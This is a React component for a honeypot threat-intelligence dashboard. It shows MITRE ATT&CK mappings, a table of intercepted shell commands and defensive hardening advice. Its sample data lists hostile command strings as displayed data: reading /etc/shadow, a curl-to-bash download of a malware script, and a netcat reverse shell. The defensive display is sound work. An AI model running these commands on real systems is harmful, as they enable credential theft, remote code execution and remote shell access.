import React from 'react';
import {
  Crosshair,
  ShieldCheck,
  AlertTriangle,
  FileCode,
  Terminal,
  Server,
  Layers,
  ArrowRight,
  TrendingUp,
  Cpu
} from 'lucide-react';

export default function ThreatIntelTab({ threatIntel }) {
  const mitreMappings = threatIntel?.mitre_attack_mappings || [
    { id: 'T1110.001', name: 'Password Guessing / Brute Force', count: 18, severity: 'High', service: 'SSH Honeypot' },
    { id: 'T1046', name: 'Network Service Discovery / Port Scan', count: 12, severity: 'Medium', service: 'Multi-Port' },
    { id: 'T1059.004', name: 'Unix Shell Execution', count: 9, severity: 'Critical', service: 'SSH Simulated Shell' },
    { id: 'T1190', name: 'Exploit Public-Facing Application', count: 8, severity: 'High', service: 'HTTP Honeypot' },
    { id: 'T1078', name: 'Valid Accounts / IoT Default Credentials', count: 5, severity: 'Medium', service: 'IoT Device MQTT' },
    { id: 'T1087', name: 'Account & Database Enumeration', count: 4, severity: 'Medium', service: 'Fake Database' },
  ];

  const defensiveRecommendations = threatIntel?.recommended_defensive_posture || [
    {
      category: 'SSH Brute-Force & Credential Spray',
      technique: 'T1110',
      action: 'Enforce Public-Key Authentication & Fail2Ban Jails',
      description: 'Disable password authentication in `/etc/ssh/sshd_config` (`PasswordAuthentication no`). Configure fail2ban to drop IPs after 3 failed authentications within 5 minutes. Implement hardware MFA keys.',
      mitreLevel: 'Preventative'
    },
    {
      category: 'Reconnaissance & Port Scanning',
      technique: 'T1046',
      action: 'Deploy Port Knocking & Perimeter Firewall Rate Limits',
      description: 'Restrict open management ports to dedicated VPN subnets. Implement stateful packet inspection (iptables/nftables) with `connlimit` to throttle rapid TCP SYN bursts across consecutive ports.',
      mitreLevel: 'Reconnaissance Hardening'
    },
    {
      category: 'Suspicious Web HTTP Probing & Directory Traversal',
      technique: 'T1190',
      action: 'Implement WAF Rules & Hardened Web Root Permissions',
      description: 'Block dot-segment path traversals (`../`, `%2e%2e`) and deny public HTTP access to sensitive extensions (`.env`, `.git`, `.bak`, `config.php`). Ensure web server executes under unprivileged `www-data` account.',
      mitreLevel: 'Application Defense'
    },
    {
      category: 'IoT MQTT Unauthorized Broker Access',
      technique: 'T1078',
      action: 'Enforce TLS Encryption & MQTT Topic Access Control Lists (ACLs)',
      description: 'Never permit anonymous MQTT broker connections. Implement client certificate verification (MQTTS on port 8883) and restrict topic publish/subscribe permissions per device UUID.',
      mitreLevel: 'IoT/OT Security'
    },
    {
      category: 'Privilege Escalation & Malicious Shell Execution',
      technique: 'T1059.004',
      action: 'Enable Linux Auditd & Restrict Sudoers Capabilities',
      description: 'Monitor shell commands using Linux `auditd` rules on `execve` syscalls. Audit `/etc/sudoers` to eliminate `NOPASSWD` directives and prevent unauthorized execution of compilers or netcat binaries.',
      mitreLevel: 'Host Hardening'
    },
  ];

  const topCommands = threatIntel?.top_suspicious_commands || [
    { command: 'cat /etc/shadow', count: 8, risk: 'Critical', category: 'Privilege Escalation' },
    { command: 'sudo -l', count: 6, risk: 'Critical', category: 'Privilege Escalation' },
    { command: 'curl -s http://.../malware.sh | bash', count: 4, risk: 'Critical', category: 'Remote Execution' },
    { command: 'nc -e /bin/sh', count: 3, risk: 'Critical', category: 'Reverse Shell' },
    { command: 'uname -a', count: 12, risk: 'Low', category: 'System Discovery' },
  ];

  return (
    <div className="space-y-6">
      {/* Header */}
      <div className="flex flex-col md:flex-row md:items-center justify-between pb-4 border-b border-slate-800">
        <div>
          <h1 className="text-xl font-mono font-bold text-slate-100 flex items-center space-x-2">
            <Crosshair className="w-5 h-5 text-cyan-400" />
            <span>THREAT INTELLIGENCE CENTER</span>
          </h1>
          <p className="text-xs text-slate-400 mt-1">
            Defensive intelligence synthesis, MITRE ATT&CK matrix cross-referencing, and actionable enterprise countermeasures.
          </p>
        </div>

        <div className="mt-3 md:mt-0 flex items-center space-x-2 text-xs font-mono text-cyan-400">
          <ShieldCheck className="w-4 h-4 text-emerald-400" />
          <span>Defensive Playbooks Synced</span>
        </div>
      </div>

      {/* MITRE ATT&CK Matrix Grid */}
      <div className="p-5 rounded-xl bg-[#0c1424] border border-slate-800 space-y-4">
        <div className="flex items-center justify-between">
          <div className="flex items-center space-x-2">
            <Layers className="w-4 h-4 text-cyan-400" />
            <h2 className="text-xs font-mono uppercase font-bold text-slate-200">
              Observed Adversary Tactics & Techniques (MITRE ATT&CK Matrix)
            </h2>
          </div>
          <span className="text-[10px] font-mono text-cyan-400 bg-cyan-950 px-2 py-0.5 rounded border border-cyan-800">
            Enterprise Matrix v14
          </span>
        </div>

        <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-3.5">
          {mitreMappings.map((m, idx) => (
            <div
              key={idx}
              className="p-3.5 rounded-lg bg-slate-900/80 border border-slate-800 hover:border-slate-700 transition-all space-y-2"
            >
              <div className="flex items-center justify-between">
                <span className="text-xs font-mono font-bold text-cyan-300">{m.id}</span>
                <span className={`text-[10px] font-mono px-1.5 py-0.5 rounded border uppercase font-bold ${
                  m.severity === 'Critical' ? 'text-rose-400 bg-rose-950/60 border-rose-800' :
                  m.severity === 'High' ? 'text-orange-400 bg-orange-950/60 border-orange-800' :
                  'text-amber-400 bg-amber-950/60 border-amber-800'
                }`}>
                  {m.severity}
                </span>
              </div>

              <h4 className="text-xs text-slate-200 font-semibold">{m.name}</h4>

              <div className="flex items-center justify-between text-[11px] font-mono text-slate-400 pt-1 border-t border-slate-800/80">
                <span>Decoy: {m.service}</span>
                <span className="text-slate-200 font-bold">{m.count} hits</span>
              </div>
            </div>
          ))}
        </div>
      </div>

      {/* Top Suspicious Commands & Malicious Payloads */}
      <div className="p-5 rounded-xl bg-[#0c1424] border border-slate-800 space-y-4">
        <div className="flex items-center justify-between">
          <div className="flex items-center space-x-2">
            <Terminal className="w-4 h-4 text-purple-400" />
            <h2 className="text-xs font-mono uppercase font-bold text-slate-200">
              Top Intercepted Shell Commands & Forensic Payloads
            </h2>
          </div>
          <span className="text-[10px] font-mono text-slate-500">Captured in Honeypot Sandbox</span>
        </div>

        <div className="overflow-x-auto">
          <table className="w-full text-left text-xs font-mono">
            <thead>
              <tr className="border-b border-slate-800 text-[10px] uppercase text-slate-500">
                <th className="py-2.5 px-3">Command String</th>
                <th className="py-2.5 px-3">Category</th>
                <th className="py-2.5 px-3">Risk Level</th>
                <th className="py-2.5 px-3 text-right">Attempts</th>
              </tr>
            </thead>
            <tbody className="divide-y divide-slate-800/60 text-[11px]">
              {topCommands.map((cmd, i) => (
                <tr key={i} className="hover:bg-slate-900/40">
                  <td className="py-2.5 px-3 text-emerald-300 font-bold max-w-xs truncate">
                    {cmd.command}
                  </td>
                  <td className="py-2.5 px-3 text-slate-300">
                    {cmd.category}
                  </td>
                  <td className="py-2.5 px-3">
                    <span className={`text-[10px] px-1.5 py-0.5 rounded border uppercase font-bold ${
                      cmd.risk === 'Critical' ? 'text-rose-400 bg-rose-950/60 border-rose-800' :
                      cmd.risk === 'High' ? 'text-orange-400 bg-orange-950/60 border-orange-800' :
                      'text-emerald-400 bg-emerald-950/60 border-emerald-800'
                    }`}>
                      {cmd.risk}
                    </span>
                  </td>
                  <td className="py-2.5 px-3 text-right text-cyan-300 font-bold">
                    {cmd.count}x
                  </td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      </div>

      {/* Actionable Enterprise Defensive Countermeasures */}
      <div className="p-5 rounded-xl bg-[#0c1424] border border-slate-800 space-y-4">
        <div className="flex items-center justify-between">
          <div className="flex items-center space-x-2">
            <ShieldCheck className="w-4 h-4 text-emerald-400" />
            <h2 className="text-xs font-mono uppercase font-bold text-slate-200">
              Recommended Enterprise Hardening & Defensive Action Plan
            </h2>
          </div>
          <span className="text-[10px] font-mono text-emerald-400 bg-emerald-950 px-2 py-0.5 rounded border border-emerald-800">
            SOC Remediation Playbooks
          </span>
        </div>

        <div className="space-y-3">
          {defensiveRecommendations.map((rec, i) => (
            <div
              key={i}
              className="p-4 rounded-lg bg-slate-900/60 border border-slate-800/80 space-y-2 text-xs"
            >
              <div className="flex flex-wrap items-center justify-between gap-2">
                <div className="flex items-center space-x-2 font-mono">
                  <span className="px-2 py-0.5 rounded bg-cyan-950 text-cyan-300 border border-cyan-800 text-[10px] font-bold">
                    {rec.technique}
                  </span>
                  <span className="text-slate-200 font-bold">{rec.category}</span>
                </div>
                <span className="text-[10px] font-mono px-2 py-0.5 rounded bg-slate-800 text-slate-300">
                  {rec.mitreLevel}
                </span>
              </div>

              <div className="font-mono text-emerald-400 text-xs font-semibold">
                Action: {rec.action}
              </div>

              <p className="text-slate-400 leading-relaxed text-[11px]">
                {rec.description}
              </p>
            </div>
          ))}
        </div>
      </div>
    </div>
  );
}
